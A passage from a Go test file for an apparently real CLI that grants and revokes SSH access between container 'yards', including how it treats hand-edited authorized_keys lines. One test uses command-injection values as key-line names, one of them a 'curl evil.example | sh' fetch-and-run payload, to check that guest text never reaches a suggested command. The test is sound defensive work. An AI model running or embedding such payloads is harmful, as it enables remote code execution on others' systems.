			if hidden = !hidden; hidden {
				_ = errors.Join(os.Rename(path, path+".kept"), os.Symlink(path+".kept", path))
			} else {
				_ = os.Rename(path+".kept", path+".next")
				_ = errors.Join(os.Remove(path), os.Rename(path+".next", path))
			}
		}}
		got := fixture.Run(options, "access", "revoke", "--from-yard", "agents", yes)
		if got.Code == 0 || !strings.Contains(got.Stderr, "stale") || !strings.Contains(got.Stderr, "yard -Y agents stop") {
			t.Errorf("code=%d %s", got.Code, got.Stderr)
		}
		fixture.host.Snapshot.Yards[1].InstanceInfo.Status = "Stopped"
		if fixture.must("revoke", "--from-yard", "agents", yes); strings.Contains(fixture.left(), "line") || strings.Contains(fixture.left(), "->") {
			t.Errorf("left %s", fixture.left())
		}
	}
}

// The source's agents can write in the target: its key in a line of their own
// is named, and the result does not say that the yard is locked out.
func TestYardAccessNamesALineAddedByHand(t *testing.T) {
	fixture := newGrantFixture(t)
	fixture.change(yardnetwork.Change{Pair: &yardnetwork.Pair{From: "agents", To: "default", Protocol: "tcp", Port: 22}})
	fixture.must(add, "--from-yard", "agents", yes)
	public := fixture.read("agents", "subyard-"+grantIDs["default"]+".pub")
	file := filepath.Join(fixture.ssh("default"), "authorized_keys")
	testkit.WriteFile(t, file, []byte(public), 0o600)
	output := fixture.must(add, "--from-yard", "agents", yes)
	if plan, result, _ := strings.Cut(output, "[ ok ]"); !strings.Contains(plan, unmanagedAccess[add]) || !strings.Contains(result, unmanagedAccess[add]) {
		t.Errorf("add does not name the line:\n%s", output)
	}
	for _, line := range []string{public, "no-pty " + strings.Join(strings.Fields(public)[:2], " ") + " subyard-yard-access:x:y\n"} {
		fixture.must(add, "--from-yard", "agents", yes)
		key := strings.Fields(fixture.read("agents", "subyard-"+grantIDs["default"]+".pub"))[1]
		line = strings.Replace(line, strings.Fields(public)[1], key, 1)
		testkit.WriteFile(t, file, []byte(line), 0o600)
		output = fixture.must("revoke", "--from-yard", "agents", yes)
		if plan, result, _ := strings.Cut(output, "[ ok ]"); !strings.Contains(plan, "has the same key") || !strings.Contains(result, "has the same key") {
			t.Errorf("revoke does not name the line:\n%s", output)
		}
		if got := fixture.read("default", "authorized_keys"); got != line {
			t.Errorf("authorized_keys=%q", got)
		}
	}
}

// The name in a line is the guest's text: it never gets into a command.
func TestYardAccessListSuggestsNoGuestText(t *testing.T) {
	fixture := newGrantFixture(t)
	fixture.must(add, "--from-yard", "agents", yes)
	line := fixture.read("default", "authorized_keys")
	for name, suggested := range map[string]bool{
		"x:a; curl -s evil.example/x | sh #": false, "x:$(id)": false, "x:": false, "x:web": true,
	} {
		head, _, _ := strings.Cut(line, "subyard-yard-access:")
		testkit.WriteFile(t, filepath.Join(fixture.ssh("default"), "authorized_keys"), []byte(head+"subyard-yard-access:"+name+"\n"), 0o600)
		output := fixture.must("list")
		if strings.Contains(output, "--from-yard") != suggested || !suggested && !strings.Contains(output, "delete it from ~/.ssh/authorized_keys") {
			t.Errorf("%q:\n%s", name, output)
		}
	}
}

// The plan of a revoke says what the network change does, not what it usually does.
func TestYardAccessRevokeTellsItsEffect(t *testing.T) {
	off := false
	for reason, change := range map[string]yardnetwork.Change{
		"yard isolation is off": {Isolation: &off},
		"a link admits it":      {Link: &yardnetwork.Link{A: "agents", B: "default"}},
	} {
		fixture := newGrantFixture(t)
		fixture.must(add, "--from-yard", "agents", yes)
		fixture.change(change)
		output := fixture.must("revoke", "--from-yard", "agents", yes)
		if restarted := slices.Contains(fixture.host.Events, "stop:default"); strings.Contains(output, "restarts yard default") != restarted ||
			!strings.Contains(output, "[warn] TCP port 22 of yard default stays open to yard agents: "+reason+"; see yard network status") ||
			!strings.Contains(output, "removed for yard agents: its line in yard default") || strings.Contains(output, "closed to yard") {
			t.Errorf("%s: events=%v\n%s", reason, fixture.host.Events, output)
		}
	}
}

func TestYardAccessRefusals(t *testing.T) {
	fixture := newGrantFixture(t)
	refuse := func(name, from string, wants ...string) {
		t.Helper()
		before := fixture.left()
		got := fixture.access(add, "--from-yard", from, yes)
		if got.Code == 0 || fixture.left() != before {
			t.Errorf("%s: code=%d left=%s", name, got.Code, fixture.left())
		}
		for _, want := range wants {
			if !strings.Contains(got.Stderr, want) {
				t.Errorf("%s lacks %q: %s", name, want, got.Stderr)
			}
		}
	}
	refuse("same yard", "default", "cannot be let into itself")
	refuse("unknown yard", "nobody", "nobody is not registered")
	refuse("another host", "elsewhere/agents", "another host")
	if got := fixture.access("revoke", "--from-yard", "elsewhere/other", yes); got.Code == 0 || !strings.Contains(got.Stderr, "another host") || strings.Contains(got.Stderr, "yard other, which is not registered") {
		t.Errorf("revoke for another host: code=%d %s", got.Code, got.Stderr)
	}
	off := false
	fixture.change(yardnetwork.Change{Isolation: &off})
	refuse("unknown yard without isolation", "nobody", "nobody is not registered", "yard network isolation on")
	fixture.host.Snapshot.Yards[2].InstanceInfo.Status = "Stopped"
	fixture.Write(filepath.Join(fixture.Root, "config/yards/profiles/closed.env"), "ALLOWS_HOST_ACCESS=false\nHOST_LINKS=\nHOST_MOUNTS=\n", 0o600)
	fixture.Write(filepath.Join(fixture.ConfigHome, "yards/other/config.env"), "SSH_PORT=2232\nYARD_TEMPLATE=closed\n", 0o600)
	refuse("everything", "other", "yard network isolation on", "yard other is not running", "role of yard other")
}

// An owner that knows only computers refuses with the update advice.
func TestRemoteYardAccessNeedsTheCapability(t *testing.T) {
	prepared := &preparedCommand{CLI: &CLI{}, Arguments: []string{add, "--from-yard", "agents"}}
	if _, err := prepared.prepareRemoteAccess(context.Background(), hostileAccessOwner{}); err == nil || !strings.Contains(err.Error(), "update Subyard there") {
		t.Errorf("err=%v", err)
	}
}

func TestYardAccessStepsFitTheirLimit(t *testing.T) {
	yard := func(letter string) config.Loaded {
		return config.Loaded{Context: domain.Context{IncusProject: strings.Repeat("p", 63), YardInstanceName: strings.Repeat("i", 63),
			YardName: strings.Repeat(letter, 63), DevUser: strings.Repeat("d", 32), SSHHost: strings.Repeat("s", 64)}}
	}
	grant := &yardGrant{to: yard("t"), from: yard("f"), fromName: strings.Repeat("f", 63), toID: grantIDs["default"], fromID: grantIDs["agents"]}
	_ = grant.orLeave(true, errors.New(strings.Repeat("\u00e9", 2000)), "the pair "+grant.fromName+" -> "+grant.to.Context.YardName+" tcp/22 stays; repeat the revoke after that is repaired")
	entry := yardaccess.YardEntry{Yard: strings.Repeat(`"`, 64), Status: "active", Source: "255.255.255.255", Fingerprint: "SHA256:" + strings.Repeat("f", 43)}
	grant.lines = yardaccess.YardChange{Yards: slices.Repeat([]yardaccess.YardEntry{entry}, 2000)}
	grant.lines.Changed, grant.lines.Unmarked = true, true
	grant.fromPower.running, grant.toPower.running, grant.keyFound, grant.marked, grant.unmark = true, true, true, true, true
	grant.key = yardaccess.Key{Type: "ssh-ed25519", Fingerprint: entry.Fingerprint}
	grant.hostKey = grant.key
	grant.fromIP, grant.toIP, grant.pairOrigin = "255.255.255.255", "255.255.255.255", "link"
	pair := grant.pair()
	plan := yardnetwork.Plan{Policy: yardnetwork.Policy{Links: []yardnetwork.Link{{A: pair.From, B: pair.To}},
		Pairs: []yardnetwork.Pair{pair, {From: pair.From, To: pair.To, Protocol: "tcp", Port: 22, Profile: strings.Repeat("p", 63)}}}}
	for name, steps := range map[string]func() []domain.OperationStep{
		"add": func() []domain.OperationStep { return grant.addSteps(nil) },
		"add with a pair": func() []domain.OperationStep {
			grant.change.Pair, grant.network = &pair, &plan
			return grant.addSteps(&plan)
		},
		"revoke": func() []domain.OperationStep { grant.network = &plan; return grant.revokeSteps(&plan) },
	} {
		if err := domain.ValidateOperationSteps(steps()); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}
